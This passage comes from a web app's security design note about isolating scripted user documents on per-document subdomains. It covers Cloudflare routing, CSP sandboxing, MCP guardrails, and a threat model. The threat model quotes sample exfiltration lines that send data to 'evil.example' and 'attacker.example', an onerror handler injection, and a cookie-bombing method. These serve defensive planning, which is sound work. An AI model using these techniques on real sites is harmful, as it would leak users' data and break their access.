never rely on `document.cookie`.

**Summary for Kyle (Decision #1):** Cookie bombing by an adversarial
`allow-same-origin` script cannot be completely closed without PSL. **Recommended
SOLO v1 posture:** keep scripted opt-in strictly **operator-only as a security
condition**, emit opportunistic `Clear-Site-Data: "cookies"` on any
`Cookie`-bearing `*.slopcafe.tech` request that reaches the Worker, optionally
add the `Document.prototype.cookie` accident-prevention prelude (honestly
documented as non-adversarial), add a **staging cookie-bomb test**, and accept
manual `slopcafe.tech` cookie clearing as the recovery path if an edge-limit
bomb ever occurs.

### 11.2 Other consumers of rendered `H` (REST/CORS, MCP `read_document`, mobile app, backup & search)

All credentialed machine surfaces stay on `slopcafe.com`, untouched — **but
script-bearing `H` does not reach `view_document` alone**. Every surface that
delivers stored rendered `H` must be accounted for before PR 4 enables scripted
writes:

- **Agent/operator REST & `CORS_ALLOWED_ORIGINS` web clients (`src/serve.ts`):**
  `/d`, `/d/search`, `/d/pack`, `/d/:id/text`, `/s/:slug/text`, `/d/:id/source`,
  `/d/:id/links`, plus Bearer-authenticated `GET /d/:id`, `GET /s/:slug`,
  `GET /d/:id/raw`, and `GET /d/:id/v/:n/raw` (including `CORS_ALLOWED_ORIGINS`
  bearer-only cross-origin access for web operator clients like Flutter Web —
  `src/cors.ts` never emits `Access-Control-Allow-Credentials`).
  - **Guardrail (PR 2 & PR 3):** On app-origin Bearer `/d/:id/raw`,
    `/d/:id/v/:n/raw`, `/d/:id`, and `/s/:slug` byte responses in multi-origin
    mode, keep static `RAW_CSP` (never adding `script-src`), **add bare CSP
    `sandbox`** (opaque origin, zero flags — no `allow-scripts`, no
    `allow-same-origin`, no `allow-popups`) so a browser or webview that ever
    renders an app-origin Bearer response directly still cannot execute scripts
    or touch `slopcafe.com`, **and emit `X-Script-Profile: static | scripted`**
    so API/CORS clients know before rendering.
- **MCP `read_document format:"html"` (`src/mcp-tools/read-document.ts`) &
  every JSON envelope returning `H`:**
  `read_document` with `representation: "rendered", format: "html"` returns raw
  stored `H` in `content` alongside `sanitizer_v`. **Guardrail (PR 3):** emit
  `script_profile: "static" | "scripted"` on **every** envelope that returns
  `H` (or lists versions) — `read_document`, `view_document`, version history,
  and backup records — so no caller ever has to infer script-bearing HTML from
  `sanitizer_v` alone.
- **Mobile app (Flutter — App Links / Universal Links in `src/app-links.ts`):**
  `/.well-known/assetlinks.json` and `/.well-known/apple-app-site-association`
  stay on `slopcafe.com` (mobile apps claim `/d/*` and `/s/*` links on the app
  domain, never `*.slopcafe.tech`), and `src/serve.ts` notes that the Flutter
  app fetches `H` over authenticated `GET /s/:slug` / `GET /d/:id`.
  - **Pre-PR-4 gate:** Before PR 4 enables any door to write scripted versions,
    **audit the Flutter app's HTML renderer** to verify how it handles
    `<script>`-bearing `H` (confirming JS does not execute inside an
    unisolated/credentialed WebView, and checking `X-Script-Profile: scripted`
    to either degrade safely or hand off to the system browser / Chrome Custom
    Tabs / `SFSafariViewController`).
- Write/curation/admin surfaces: `POST /d`, `PUT /d/:id`, `DELETE /d/:id`,
  `PUT /d/:id/{tags,status}`, `/admin/*`, `/d/:id/manage`, `/mcp`.
- **Text derivation, FTS5, and Vectorize:** `sanitizer/src/markdown.rs` already
  skips `<script>`, `<style>`, and `<noscript>` subtrees (`"script" | "style" |
  "noscript" => {}`), so `/text`, `read_document format:"markdown"`, FTS5
  search, and Vectorize chunk embeddings will not ingest raw JavaScript source.
  *(Trade-off: scripted versions whose visible content is constructed
  dynamically by JS will produce empty or sparse text in `/text`, FTS5,
  Vectorize, and context packs — see open decision #10.)*
- **Backup & restore (`src/backup.ts`, issue #9):** `POST /admin/restore`
  re-renders every live version's `H` from retained source `S`. Once scripted
  versions exist, `BackupRecordSchema` (`src/contract.ts`) and `src/backup.ts`
  must serialize and replay each **version's** `script_profile` so restore
  re-sanitizes every version through its own matching profile rather than
  silently stripping scripts (or enabling scripts on static versions).
- **Advisories & audit (`src/advisories.ts`, `src/audit.ts`):** `advisories.ts`
  currently reports `<script>` and form/button elements as stripped; scripted
  writes need matching advisory rules. Any operator-gated scripted write or
  profile change should emit an `audit_events` row (never logging capability
  tokens).

### 11.3 MCP & MCP Apps (`docs/design/mcp-apps-design.md`)

All eleven MCP tools (`src/mcp.ts`, `src/mcp-tools/*.ts`, gated via
`src/mcp-toolset.ts`) stay on `slopcafe.com/mcp`, and every `url` returned by
MCP tools (`https://slopcafe.com/d/:id`) stays on the app origin.

**Critical guardrail for `view_document` (MCP Apps, SEP-1865):**
`view_document` (opt-in via `?toolset=full` or `?tools=`, excluded from
`DEFAULT_MCP_TOOLS` since 2026-09-06; post-publish previews on write tools were
withdrawn the same day) delivers sanitized `H` in `structuredContent` to
`src/mcp-app-template.html`. That template runs inside the MCP host's iframe
(with `script-src 'unsafe-inline'` so its own JSON-RPC `postMessage` bridge can
run) and renders `H` in a nested `<iframe id="doc" sandbox="allow-same-origin">`
(no `allow-scripts`), with a **shadow-root degraded fallback** (`#doc-fallback`)
if `srcdoc` fails. As [`mcp-apps-design.md`](mcp-apps-design.md) states, that
fallback's safety rests on **"sanitized H is script-free by construction."**

If a scripted version's stored `H` reaches `view_document`:
- In the nested `srcdoc` iframe (`sandbox="allow-same-origin"`, scripts off),
  scripts will not run anyway, leaving interactive docs broken inline.
- In the shadow-root fallback (`#doc-fallback`, populated via
  `fallbackShadow.innerHTML = html`), `<script>` elements inserted via
  `innerHTML` do **not** execute per HTML5, **but `on*=` inline event handlers**
  (e.g., `<img src=x onerror=…>`, as `src/mcp-app-template.html`'s own comment
  notes) **do** execute inside the template's own context with full access to
  the authenticated `postMessage` bridge (`ui/open-link`, proxied `tools/call`).

That behavior is both a strong reason to **keep `on*=` attributes stripped** in
decision #5 (requiring `<script>` + `addEventListener`) and why **scripted
versions must never reach `#doc-fallback`** (nor rely on MCP Apps to execute
document JS). The `view_document` guardrail lands in **PR 3** (before any door
can write scripted versions in PR 4): when a requested version's profile is
scripted, `view_document` must either (a) return a metadata-only/degraded state
telling the template to render a card with "Open on the web"
(`https://slopcafe.com/d/:id`), or (b) pass the document through the static
sanitizer before emitting it to `view_document` with a banner noting scripts run
on the web (Decision #11).

## 12. wrangler / DNS / TLS (`*.slopcafe.tech` on Cloudflare)

In gitignored `wrangler.toml` (modeled in `wrangler.toml.example`):

```toml
workers_dev = false
preview_urls = false

routes = [
  { pattern = "slopcafe.com",      custom_domain = true },
  { pattern = "*.slopcafe.tech/*", zone_name = "slopcafe.tech" },
  # Recommended for HSTS preload (Decision #4): bind bare apex (with proxied
  # AAAA @ -> 100::) so https://slopcafe.tech answers with the HSTS header
  # (either opaque 404 from Worker or an HTTPS 302 -> https://slopcafe.com):
  { pattern = "slopcafe.tech/*",   zone_name = "slopcafe.tech" },
]
```

Cloudflare mechanics verified against Cloudflare's Workers, DNS, Ruleset Engine,
and Universal SSL documentation:

- **Workers Custom Domains vs. Workers Routes for wildcards (verified):**
  Cloudflare **Workers Custom Domains (`custom_domain = true`) do NOT support
  wildcards (`*`)** — they accept exact hostnames only (such as `slopcafe.com`).
  Wildcard subdomain matching requires a **Workers Route** (`*.slopcafe.tech/*`)
  explicitly bound to the zone via `zone_name = "slopcafe.tech"` (or `zone_id`).
- **Proxied wildcard DNS record required (verified):** Unlike Custom Domains
  (which auto-provision DNS records), a Workers Route requires an existing
  **proxied (orange-cloud)** DNS record in the `slopcafe.tech` Cloudflare zone
  so Cloudflare's edge accepts traffic for arbitrary `<docid>.slopcafe.tech`
  subdomains:
  - **Type:** `AAAA` (or `A`)
  - **Name:** `*`
  - **Target:** `100::` (RFC 6666 discard IPv6 placeholder — standard for
    Workers-only proxied routes; fails cleanly if the route is ever detached)
  - **Proxy status:** **Proxied** (orange cloud) — supported on **all Cloudflare
    plans, including the Free plan**.
  - **Apex record (recommended for HSTS preload, Decision #4):** also create a
    proxied `AAAA @ → 100::` record for bare `slopcafe.tech`.
- **Wildcard TLS certificate coverage (verified):** Cloudflare's free
  **Universal SSL** automatically provisions an edge certificate covering both
  the zone apex (`slopcafe.tech`) and **first-level wildcards
  (`*.slopcafe.tech`)**. Because every `<docid>.slopcafe.tech` origin is
  strictly a **single first-level subdomain** (one 26-char or 27-char `[a-z2-7]`
  label, never deeper like `a.b.slopcafe.tech`), **Universal SSL covers all
  per-document origins at zero extra cost — no Advanced Certificate Manager
  (ACM) is needed.**
- **TLS, Always Use HTTPS & HSTS (`includeSubDomains; preload`) on `.tech`
  (coupled with Decision #4):**
  Unlike `.dev` or `.app`, `.tech` is **not** on the browser HSTS preload list,
  and proxied Cloudflare zones answer plain `http://` until switched off (see
  [`../cloudflare-setup.md`](../cloudflare-setup.md)). Because `?t=` capability
  tokens travel in `<docid>.slopcafe.tech` URLs, **SSL/TLS → Edge Certificates →
  Always Use HTTPS** **must** be enabled on `slopcafe.tech` independently of
  `slopcafe.com`.
  **Why HSTS on `<docA>.slopcafe.tech` does NOT protect sibling `<docB>`:**
  Under RFC 6797, `Strict-Transport-Security: max-age=31536000;
  includeSubDomains` sent from `https://<docA>.slopcafe.tech` covers
  `<docA>.slopcafe.tech` and `*.<docA>.slopcafe.tech` only — **not** sibling
  `https://<docB>.slopcafe.tech`. Because visitors never normally visit bare
  `https://slopcafe.tech`, the **only** way to protect arbitrary sibling
  `<docid>.slopcafe.tech` origins on first visit is submitting `slopcafe.tech`
  to the browser **HSTS preload list (`hstspreload.org`)**.
  **`hstspreload.org` apex requirements (verified):** preload submission
  requires the apex `slopcafe.tech` to: (1) serve a valid HTTPS certificate,
  (2) redirect `http://slopcafe.tech` → `https://slopcafe.tech` on the **same
  host first** (never jumping directly to `https://slopcafe.com` in one hop),
  and (3) return `Strict-Transport-Security: max-age=31536000;
  includeSubDomains; preload` on `https://slopcafe.tech` (which can then return
  opaque `404` or an HTTPS `302` → `https://slopcafe.com`). That conflicts with
  an unrouted apex with no DNS record, so Decision #4 decides apex proxying and
  HSTS preload together (**proxied apex + HSTS preload recommended**).
- **New-zone defaults & `/cdn-cgi/*` (staging & production provisioning
  checklist — required in PR 2):**
  - **`/cdn-cgi/*` caveat:** Cloudflare serves built-in edge endpoints under
    `/cdn-cgi/*` (e.g., `/cdn-cgi/trace`, challenge/email-decode paths) on every
    proxied host outside the Worker, so Worker-level routing alone does not
    remove `/cdn-cgi/*`.
  - **Disable Cloudflare HTML/script-injecting defaults on `slopcafe.tech`:**
    New Cloudflare zones enable **Email Address Obfuscation** (Scrape Shield)
    **by default** (Cloudflare docs note Worker-generated HTML is exempt in
    some paths, but verify and explicitly turn it off). Before enabling
    `CONTENT_ORIGIN`, verify all of the following on the `slopcafe.tech` zone:
    1. **Email Address Obfuscation (Scrape Shield):** **Off** (prevents
       `/cdn-cgi/scripts/…/email-decode.min.js` injection or email rewriting).
    2. **Rocket Loader:** **Off**.
    3. **Cloudflare Web Analytics automatic RUM script injection:** **Off**.
    4. **Bot Fight Mode:** **Off** (or verified not to inject challenge
       scripts/cookies onto iframe `/raw` subresource loads).
    5. **Cloudflare Access / edge login:** **NEVER enabled** on `slopcafe.tech`
       (would set `CF_Authorization` cookies on the content domain, §11.1).
    6. **Always Use HTTPS:** **On**; **HSTS:** `max-age=31536000;
       includeSubDomains; preload` (with proxied apex, Decision #4).
    7. **Optional hygiene:** Request Header Transform Rule removing incoming
       `Cookie` on `*.slopcafe.tech` (keeps normal-sized cookies out of Worker
       requests/logs, while remembering it does **not** prevent >128 KB edge
       cookie bombing, §11.1).
- **Required PR 2 WAF & rate-limiting gate (protecting the shared Worker
  request budget):**
  `slopcafe.tech` is a separate Cloudflare zone (settings do not inherit from
  `slopcafe.com`), and `*.slopcafe.tech/*` invokes the **same Worker** serving
  `slopcafe.com`. Without an edge filter, traffic to arbitrary random
  `<garbage>.slopcafe.tech` subdomains consumes the shared Workers invocation
  budget. **Before enabling `CONTENT_ORIGIN` in production (PR 2), provision:**
  1. **WAF Custom Rule on `slopcafe.tech`** blocking invalid hosts, methods,
     and paths at the edge *before* the Worker runs. *(Note on Cloudflare plan
     operators, verified: regex `matches` requires Business/Enterprise, whereas
     `len()`, `ends_with`, `starts_with`, and `wildcard` work on **all plans
     including Free**.)* A Free-plan-compatible rule blocks requests unless:
     - `http.request.method in {"GET" "HEAD"}`, AND
     - (`http.host eq "slopcafe.tech"` if apex is proxied for HSTS, OR
       (`len(http.host) eq 40` for 26-char HMAC label / `41` for 27-char base32
       label, `ends_with(http.host, ".slopcafe.tech")`, AND
       `not (http.host wildcard "*.*.slopcafe.tech")`)), AND
     - path starts with `/d/`, `/s/`, or `/docs` (or `http.host eq "slopcafe.tech"`).
     *(On Business/Enterprise, `http.host matches "^[a-z2-7]{26}\\.slopcafe\\.tech$"`
     tightens the charset check further at the edge.)*
  2. **Zone Rate Limiting rule** on `slopcafe.tech` capping burst requests per
     IP so wildcard abuse cannot starve `slopcafe.com`.
  3. **`workers_dev = false` and `preview_urls = false`** in production
     `wrangler.toml` (`wrangler.toml.example` ships `workers_dev = true` for
     zero-DNS onboarding), backed by `withContentOrigin`'s fail-closed host
     check (§4).
- **Single canonical app origin (`www`):** `frame-ancestors https://slopcafe.com`
  matches one exact origin. If `www.slopcafe.com` is also hosted, redirect it
  to `https://slopcafe.com` at Cloudflare's edge rather than serving shells on
  `www`, or `frame-ancestors` will refuse to embed `<docid>.slopcafe.tech`
  inside `www.slopcafe.com`.
- **Unverified / live-staging checks required before production:** End-to-end
  behavior on the live `slopcafe.tech` Cloudflare zone — Universal SSL issuance
  for `*.slopcafe.tech`, Always Use HTTPS + HSTS response headers on both apex
  and wildcard Workers Route responses (`hstspreload.org` eligibility), new-zone
  defaults disabled (confirming zero `/cdn-cgi/` script injection on `/raw`),
  WAF + Rate Limit behavior, and the **cookie-bombing test** (actual edge error
  status above 128 KB and whether Custom Error Rules can attach
  `Clear-Site-Data: "cookies"`) — is **unverified live** until staging
  deployment (no DNS or Wrangler changes in this design PR) and must be verified
  during PR 2 / PR 4 staging rollout.
- **Local dev & staging (important `localhost` cookie & Safari caveats):**
  `wrangler dev` cannot bind real custom domains; exercise per-document origins
  locally using `APP_ORIGIN = "http://127.0.0.1:8787"` and `CONTENT_ORIGIN =
  "http://localhost:8787"`, generating `http://<docid>.localhost:8787`. Chrome
  and Firefox resolve `*.localhost` to loopback with zero `/etc/hosts` edits
  and give `<docA>.localhost:8787` vs `<docB>.localhost:8787` independent
  `localStorage`/`IndexedDB`. **Two critical local-dev limits:**
  1. **Local dev CANNOT test parent-domain cookie claims:** `localhost` is
     itself treated as a public suffix by browsers, so `<docA>.localhost` and
     `<docB>.localhost` are cross-site to each other and
     `document.cookie = "…; Domain=localhost"` is silently rejected. Any
     parent-domain cookie isolation or cookie-bombing test passes **vacuously**
     on `*.localhost` — **mark all parent-domain cookie and cookie-bombing
     tests staging-only** (real `slopcafe.com` + `*.slopcafe.tech`, or a local
     non-PSL `.test` domain in `/etc/hosts`).
  2. **Safari `*.localhost` resolution:** Safari resolves `*.localhost`
     natively only on **macOS 26 (Safari 26) and later**; earlier macOS
     versions require `dnsmasq` or `/etc/hosts` entries.
  E2E `curl` scripts can also send explicit `Host: <docid>.slopcafe.tech`
  headers against `wrangler dev`. Verify real HTTPS + wildcard TLS + parent
  cookies + Chrome 3P-cookie-blocked / Incognito + Safari storage behavior on
  staging before enabling rung 3 in production.

## 13. Seams summary (files this touches when built)

- `src/env.ts` + `wrangler.toml.example` (and local `wrangler.toml`) —
  `APP_ORIGIN`, `CONTENT_ORIGIN`, `ALLOW_DOCUMENT_SCRIPTS`, `CAP_EPOCH` vars,
  plus dedicated permanent secret `ORIGIN_LABEL_KEY` (if Decision #3 Option A
  HMAC label is chosen) and commented wildcard + apex Workers Route examples
  (`*.slopcafe.tech/*`, `slopcafe.tech/*`, `zone_name = "slopcafe.tech"`).
- `src/content-origin.ts` (new, pure leaf) — single-reader config helpers
  (`appOrigin`, `contentOrigin`, `allowDocumentScripts`, `capEpoch`), config
  ladder enforcement, DNS-label helper (`docOriginLabel` keyed HMAC or
  `encodeDocOriginLabel`/`decodeDocOriginLabel` base32 bijection per Decision
  #3), `docOrigin(env, publicId)`, `parseContentHost(host, env)`
  (lowercase-then-match), and URL builders (`rawSrc`, `versionRawSrc`).
- `src/content-cap.ts` (new, pure leaf) — `mintContentCap` / `verifyContentCap`
  reusing `hmacSha256Hex` + `timingSafeEqual` from `src/auth.ts` (with 64-char
  hex length/charset check before compare, exact string `d`, safe integer
  `v >= 1`), unit-tested like `src/conditional.ts` and `src/session.ts` and
  wired into shells/content handler in PR 2.
- `src/index.ts` — outermost `withContentOrigin` wrapper outside `wrapWithOAuth`
  and `withCors` (sharing `withHeadSupport` on the content branch),
  exact-matching `APP_ORIGIN` host, strictly matching `<docid>.slopcafe.tech`,
  and returning opaque `404` for bare `slopcafe.tech` (or HTTPS apex HSTS/302
  per Decision #4) and all unknown hosts, plus non-secret content-origin
  diagnostics in `/healthz`.
- `src/serve-policy.ts` — parameterized CSP/sandbox builders
  (`shellCsp(env, publicId)` emitting exact load-bearing `frame-src
  https://<docid>.slopcafe.tech`, `rawCsp(env, { scripted, isVersionPreview })`
  emitting explicit `worker-src 'none'; child-src 'none'; frame-src 'none';
  object-src 'none'; manifest-src 'none'` and HTTP CSP `sandbox` on every
  content-origin `/raw` response — `sandbox allow-scripts allow-same-origin`
  for live scripted, `sandbox allow-scripts` for `/v/:n` scripted previews,
  `sandbox allow-popups allow-popups-to-escape-sandbox` for static — plus
  `script-src` without `'self'`, explicit `connect-src 'none'`, `webrtc 'block'`,
  and `data:`-only `img-src`/`font-src` on scripted versions; bare `sandbox`
  on app-origin Bearer `/raw`/`/d/:id`/`/s/:slug` in multi-origin mode;
  `iframeSandbox({ scripted, isVersionPreview })`), content hardening headers
  (`Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`),
  and `Cross-Origin-Opener-Policy: same-origin` for app-origin HTML, keeping
  static defaults byte-identical when `CONTENT_ORIGIN` is unset.
- `src/serve-shell.ts` — update all shells (`serveHomepage`, `serveShell`,
  `serveVersionShell`, `renderShell`) to read the **served version's** script
  profile, emit exact per-doc `SHELL_CSP`, COOP, per-document content-origin
  iframe `src` (`https://<docid>.slopcafe.tech/d/:id/raw` with minted capability
  token for private docs and all historical versions), per-version `sandbox`
  attribute (omitting `allow-same-origin` on `/v/:n` by default), the visible
  "Scripted document" chrome marker (plus optional "Open standalone" link for
  public scripted docs only per Decision #2 and "Reset saved state" affordance),
  and keep `SHELL_SCRIPT` free of any `message` event listener (pinned test).
- `src/serve.ts` — update `serveBySlug` shell iframe `src` + per-version
  profile; add content-branch `serveContentRaw` / `serveContentVersionRaw`
  (enforcing host-to-path binding before D1, `Service-Worker` header → `404`,
  `SERVED_VER_SQL`, capability-token verification serving exact version `v`,
  optional `Sec-Fetch-Dest: iframe` gate on private scripted `/raw` per
  Decision #2, opportunistic `Clear-Site-Data: "cookies"` when `Cookie` is
  present, per-origin `Clear-Site-Data: "storage"` reset endpoint, HTTP CSP
  `sandbox` + hardening headers, `If-None-Match` after gate, and Markdown theme
  prefix) and syntactic `302` redirects for `/s/*`, `/docs*`, and `/d/*` not
  ending in `/raw`; restrict app-origin `/raw` in multi-origin mode to
  Bearer-authenticated API reads only (with bare CSP `sandbox` and
  `X-Script-Profile`).
- `migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
  `src/advisories.ts`, `src/document-write.ts`, `src/document-read.ts`,
  `src/contract.ts`, `src/backup.ts`, `src/audit.ts`,
  `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
  `src/mcp-app-template.html`, `openapi.json` — per-version
  `versions.script_profile`, scripted sanitizer profile (`sanitize_scripted`)
  with its own version stamp (leaving static `sanitizer_version()` untouched),
  profile in `updateDocumentCore`'s no-op collapse key, `script_profile` added
  to every envelope returning `H` (`read_document`, `view_document`, history,
  backups), advisories, per-version backup/restore preservation, audit events,
  and the MCP Apps `view_document` guardrail (landed in PR 3 before any door
  can write scripted versions).
- **Mobile app (Flutter — external repo, pre-PR-4 gate):** audit HTML renderer
  for `/d/*` and `/s/*` App Links / Universal Links and `X-Script-Profile:
  scripted` handling before enabling scripted writes in PR 4 (§11.2).
- `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
  `src/console.ts`, `src/mcp-tools/*` — operator-only opt-in write controls
  (required security condition per Decision #1 & #7) and
  `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML pages.
- Docs sync at build time: `docs/security-model.md`, `docs/http-api.md`,
  `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
  `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §0/§5/§7,
  `CLAUDE.md`, `README.md`, this note's status flip, and `npm run build:docs`.

## 14. Threat model

- **Why `allow-scripts allow-same-origin` is NOT a sandbox escape here.**
  An embedded document can strip its own `<iframe sandbox>` attribute only if it
  is same-origin with its parent page (`window.frameElement` /
  `window.parent.document`). Because `<docid>.slopcafe.tech` is a different
  registrable domain from `slopcafe.com`, the Same-Origin Policy blocks parent
  access unconditionally (`document.domain` setter also throws under sandbox);
  because `<docid>` is unique to that document (and enforced via host-to-path
  binding before D1), no sibling document shares the origin; and because
  `slopcafe.tech` holds no app cookies, there are no app credentials to steal.
  The shell (`src/serve-shell.ts` / `SHELL_SCRIPT`) registers **no `message`
  event listener** (pinned by tests). Single-domain mode refuses
  `ALLOW_DOCUMENT_SCRIPTS` outright (§5).
- **Cross-document origin binding (`hostLabel === expected(pathId)`).** Every
  content `/raw` request validates that the host label matches `:id` in the
  path (and `token.d` on private/historical reads) **before touching D1**.
  Document A's origin can never serve Document B's bytes, preventing
  origin-confusion attacks on `localStorage`/`IndexedDB`.
- **Explicit worker & Service Worker denial.** `RAW_CSP` emits explicit
  `worker-src 'none'; child-src 'none'; frame-src 'none'; object-src 'none';
  manifest-src 'none'` rather than relying on `default-src 'none'` (since
  `worker-src` falls back to `script-src`, not `default-src`, once `script-src`
  is set). Scripted `script-src` never includes `'self'`, content hosts never
  emit a JavaScript MIME type, and `contentHandler` returns opaque `404` for
  any request carrying a `Service-Worker` header — preventing a Service Worker
  from persisting past revoke and intercepting future `?t=` tokens (§8).
- **Framed self-navigation vs. top-level `/raw` self-navigation (HIGH).**
  `sandbox` never stops a context from navigating *itself* (`location =
  "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support.
  - **Framed in `slopcafe.com`:** `SHELL_CSP`'s exact `frame-src
    https://<docid>.slopcafe.tech` is a **load-bearing control** that blocks
    the iframe from navigating to any off-origin URL.
  - **Opened top-level:** HTTP CSP `sandbox allow-scripts allow-same-origin`
    still blocks popups, modals, forms, and downloads, **but nothing blocks
    self-navigation**: a top-level scripted doc can exfiltrate its body, typed
    input, `localStorage`, and `?t=` token in one line and land the tab on a
    phishing page. Decision #2 therefore recommends **framed-only for private
    scripted docs** (`Sec-Fetch-Dest: iframe`), restricting top-level
    standalone access to public docs (or requiring explicit acceptance of this
    residual if Kyle enables private standalone for Safari persistence).
- **Cookie bombing (`Domain=slopcafe.tech`) — permanent non-PSL residual (HIGH).**
  A scripted doc with `allow-same-origin` can write >128 KB of
  `Domain=slopcafe.tech` cookies, exceeding Cloudflare's edge request header
  limit (enforced *before* Transform Rules and Workers run) and breaking every
  `*.slopcafe.tech` host in that browser — including static docs if Decision #9
  moves them there — until the user manually clears `slopcafe.tech` cookies
  (`slopcafe.com` is unaffected). PSL is not a realistic fix for SOLO (≥2-year
  registration + PSL declines small projects not serving thousands of users),
  and JS `Document.prototype.cookie` neutering is bypassable via `about:blank`
  iframes. **Mitigation:** keep scripted opt-in strictly **operator-only as a
  security condition** (Decision #1 & #7), emit opportunistic
  `Clear-Site-Data: "cookies"` on any `Cookie`-bearing request reaching
  `contentHandler` (auto-healing sub-128 KB cookies without touching
  `localStorage`/`IndexedDB`), never attach Cloudflare Access to
  `slopcafe.tech`, and test cookie-bombing on staging (§11.1).
- **`public_id` exposure in DNS & TLS SNI (MEDIUM).** Moving a reversible
  base32 encoding of `public_id` into the subdomain exposes it to DNS resolver
  logs and non-ECH TLS ClientHello SNI — and for an unlisted public doc,
  `public_id` is the entire read capability. **Mitigation (Decision #3
  recommended):** use a keyed one-way HMAC label (`ORIGIN_LABEL_KEY`) checked
  forward against `:id` so `public_id` cannot be inverted from DNS or SNI
  (with the operational constraint that `ORIGIN_LABEL_KEY` must never rotate).
- **Capability-URL exposure.** The `?t=` token is a bearer capability for its
  TTL (~5 min) — anyone who obtains it reads that exact doc-version on that
  document's origin until it expires. Bounded by the short TTL,
  `Referrer-Policy: no-referrer` (no referer leak), `Always Use HTTPS` +
  HSTS preload on `slopcafe.tech` via a proxied apex (Decision #4 — required
  for sibling-subdomain HTTPS enforcement on first visit, §12), and in framed
  mode the token living in an iframe `src` rather than the address bar (and
  blocked from top-level self-navigation if private scripted docs are
  framed-only per Decision #2).
  *Operational caveat:* if Cloudflare Workers Logs (`[observability]`,
  `wrangler.toml.example`) are enabled, Cloudflare automatically logs the
  request line including query strings (`?t=…`) inside the operator's own
  Cloudflare account; never add application-level `console.log` calls that echo
  request URLs or tokens.
- **Unknown-host fail-closed & shared Worker budget.** In multi-origin mode,
  `withContentOrigin` exact-matches `APP_ORIGIN` host, strictly matches
  `<docid>.slopcafe.tech`, and returns opaque `404` for everything else —
  backed by `workers_dev = false`, `preview_urls = false`, and the **required
  PR 2 Cloudflare WAF + Rate Limiting rules** on `slopcafe.tech` (§12).
- **Revocation still gates.** Both `/d/:id/raw` and `/d/:id/v/:n/raw` on the
  content branch check D1 existence + `revoked_at IS NULL` before serving bytes
  (§6), so a revoke kills a leaked token immediately — the token authorizes
  *visibility/history*, never *existence*.
- **Publication boundary (#43) still holds.** Public `/d/:id/raw` on
  `<docid>.slopcafe.tech` resolves through `SERVED_VER_SQL` (`published_ver`)
  and ignores `?t=`; `/d/:id/v/:n/raw` always requires an operator-minted
  `"version"` token even for public documents. An agent write to a public
  document still cannot reach anonymous readers without operator promotion.
- **No existence oracle.** Every failure on `<docid>.slopcafe.tech` (invalid
  label, host/path mismatch, `Service-Worker` header, missing doc, revoked doc,
  absent version row, no token, bad/expired/wrong-doc/wrong-scope token)
  returns the same opaque `404`. `If-None-Match` → `304` runs strictly *after*
  the gate.
- **No OAuth/API/CORS surface on `*.slopcafe.tech`.** Because
  `withContentOrigin` sits outside `wrapWithOAuth` and `withCors`, content
  origins expose zero OAuth endpoints, zero MCP routes, and zero CORS
  preflights at the Worker layer (Cloudflare's edge still owns `/cdn-cgi/*`,
  §12).
- **All-consumer `H` isolation (MCP Apps, `read_document`, Bearer `/raw`,
  mobile app).** Scripted versions never reach `src/mcp-app-template.html`'s
  shadow-root fallback (`#doc-fallback`, PR 3 guardrail, plus keeping `on*=`
  stripped in Decision #5); `script_profile` is emitted on every envelope
  returning `H` (`read_document format:"html"`, `view_document`, HTTP
  `X-Script-Profile`); app-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` add
  bare CSP `sandbox`; and the Flutter mobile app renderer is audited before
  PR 4 (§11.2–§11.3).
- **What the isolation buys.** A scripted version on `<docid>.slopcafe.tech`
  runs in its own unique per-document origin on a distinct registrable domain
  (`Origin-Agent-Cluster: ?1`, `Cross-Origin-Resource-Policy: same-origin`,
  `Permissions-Policy` deny-all, `X-DNS-Prefetch-Control: off`), with its own
  private `localStorage`/`IndexedDB`, no app cookies, no app DOM, no
  sibling-document storage or DOM access, no Service Workers or Web Workers,
  no `fetch`/XHR/`WebSocket`/`EventSource`/`sendBeacon` under
  `connect-src 'none'`, no subresource loads from `<docid>.slopcafe.tech`
  (`img-src data:; font-src data:`), no popups/modals/forms in v1, no framed
  self-navigation (blocked by `SHELL_CSP`'s exact `frame-src`), and no sandbox
  break-out.
- **Residual exfiltration, DoS & phishing channels on scripted docs.**
  `connect-src 'none'` does **not** mean "zero exfiltration":
  1. *Top-level self-navigation (`location = "https://evil.example/?d=…"`):*
     blocked when framed by `SHELL_CSP`'s exact `frame-src`, **unblocked if
     opened top-level** because `sandbox` allows self-navigation and CSP
     `navigate-to` has zero browser support. Mitigated for private docs by
     Decision #2 (framed-only via `Sec-Fetch-Dest: iframe`); remains a residual
     on any public scripted doc opened standalone (or private docs if Kyle
     chooses Decision #2's alternative).
  2. *DNS prefetch (`<link rel="dns-prefetch">`):* CSP `default-src 'none'`
     does not reliably block DNS prefetching across all engines; mitigated
     belt-and-suspenders by `X-DNS-Prefetch-Control: off` on content `/raw`,
     still listed as a residual channel.
  3. *WebRTC (STUN/DNS):* `connect-src 'none'` does not govern WebRTC;
     `webrtc 'block'` closes it in supporting engines, leaving residual
     STUN/DNS exposure on browsers that do not enforce `webrtc 'block'`.
  4. *Popups / `window.open`:* closed in v1 by omitting `allow-popups` and
     `allow-popups-to-escape-sandbox` on scripted frames (`sandbox="allow-scripts
     allow-same-origin"` only). If ever re-enabled, a script's `window.open()`
     retains a handle to an unsandboxed popup and can both exfiltrate data in
     the URL and re-navigate the popup to a phishing target.
  5. *User-clicked or copied script-built links:* a script can dynamically
     build `<a href="https://attacker.example/?d=…">`; even without popups, a
     user who middle-clicks, Cmd/Ctrl-clicks, or copies and opens that link
     carries the URL payload out.
  6. *Self-token visibility (`location.href`):* a script running in
     `/d/:id/raw?t=<token>` can read its own `?t=` query parameter from
     `location.href`. That grants nothing beyond the doc-version it is already
     executing inside (for its ~5 min TTL), and requires one of the channels
     above to leave the frame.
  7. *UI spoofing under the app address bar:* a scripted doc renders inside the
     `slopcafe.com` shell; mitigated by the visible "Scripted document" shell
